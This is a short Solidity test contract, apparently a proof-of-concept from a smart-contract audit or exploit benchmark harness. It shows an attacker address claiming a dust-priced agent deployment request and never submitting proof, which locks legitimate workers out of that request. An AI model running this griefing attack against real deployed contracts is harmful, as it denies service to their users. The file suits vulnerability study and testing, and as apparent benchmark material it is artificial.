// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L10_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    address internal constant LEGIT_WORKER = address(0xCAFE);
    address internal constant USER = address(0x1234);

    function _createDustRequest(bytes32 pid, string memory proposal) internal returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createAgentWithToken(pid, proposal, address(0), "https://example.com", address(mockToken));
    }

    function _claimData(bytes32 pid, bytes32 req) internal pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Admin configures a dust-priced payment token.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);

        mockToken.mint(USER, 1000);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Baseline: a fresh dust-paid request is claimable by a legitimate worker.
        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 req1 = _createDustRequest(pid1, "proposal-one");
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("legitClaim", address(blueprint), _claimData(pid1, req1));
        assertTrue(okBefore, "baseline claim failed");

        // Attack: malicious worker claims a fresh dust-paid request and never submits proof.
        bytes32 pid2 = bytes32(uint256(0x1002));
        bytes32 req2 = _createDustRequest(pid2, "proposal-two");
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Legitimate worker can no longer claim the fresh request.
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("legitClaim", address(blueprint), _claimData(pid2, req2));
        assertFalse(okAfter, "legit worker still able to claim locked request");
    }
}
